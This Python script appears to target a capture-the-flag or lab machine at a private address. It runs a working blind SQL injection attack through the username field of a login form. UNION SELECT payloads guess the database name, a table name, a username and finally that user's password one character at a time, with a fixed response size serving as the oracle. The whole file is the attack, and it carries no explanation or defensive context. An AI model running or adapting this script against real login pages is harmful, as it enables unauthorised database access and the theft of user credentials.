import requests

probe = '+-{}(), abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_'
url = 'http://10.10.50.107/index.php'
headers = {
    'Host': '10.10.50.107',
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Accept-Encoding': 'gzip, deflate, br',
    'Content-Type': 'application/x-www-form-urlencoded',
    'Origin': '10.10.50.107',
    'Connection': 'close',
    'Referer': 'http://10.10.50.107/index.php',
    'Upgrade-Insecure-Requests': '1'
}
db_name = ''
table_name = ''
user_name = ''
password = ''

state = 1
while state < 5:
    for elem in probe:
        if state == 1:
            query = "' UNION SELECT 1,2,3,4 where database() like '{sub}%';-- -".format(sub=db_name + elem)
        elif state == 2:
            query = "' UNION SELECT 1,2,3,4 FROM information_schema.tables WHERE table_schema = '{db}' and table_name like '{sub}%';-- -".format(
                sub=table_name + elem, db=db_name)
        elif state == 3:
            query = "' UNION SELECT 1,2,3,4 from {tb} where username like '{sub}%' -- -".format(sub=user_name + elem,
                                                                                                tb=table_name)
        elif state == 4:
            query = "' UNION SELECT 1,2,3,4 from {tb} where username = '{user}' and password like BINARY '{sub}%' -- -".format(
                sub=password + elem, tb=table_name, user=user_name)

        data = {
            'username': query,
            'password': '123456'
        }
        response = requests.post(url, headers=headers, data=data, allow_redirects=True)
        # print("Size of Response Content:", len(response.content), "bytes")
        if len(response.content) == 618:
            if state == 1:
                db_name += elem
            if state == 2:
                table_name += elem
            if state == 3:
                user_name += elem
            if state == 4:
                password += elem
            break
        if elem == probe[-1]:
            print('\033[K')
            if state == 1:
                print("database:\t" + db_name)
            elif state == 2:
                print("table:\t\t" + table_name)
            elif state == 3:
                print("user:\t\t" + user_name)
            elif state == 4:
                print("password:\t" + password)
            state = state + 1
        if elem != "\n":
            if state == 1:
                print("database:\t" + db_name + elem, end='\r')
            elif state == 2:
                print("table:\t\t" + table_name + elem, end='\r')
            elif state == 3:
                print("user:\t\t" + user_name + elem, end='\r')
            elif state == 4:
                print("password:\t" + password + elem, end='\r')
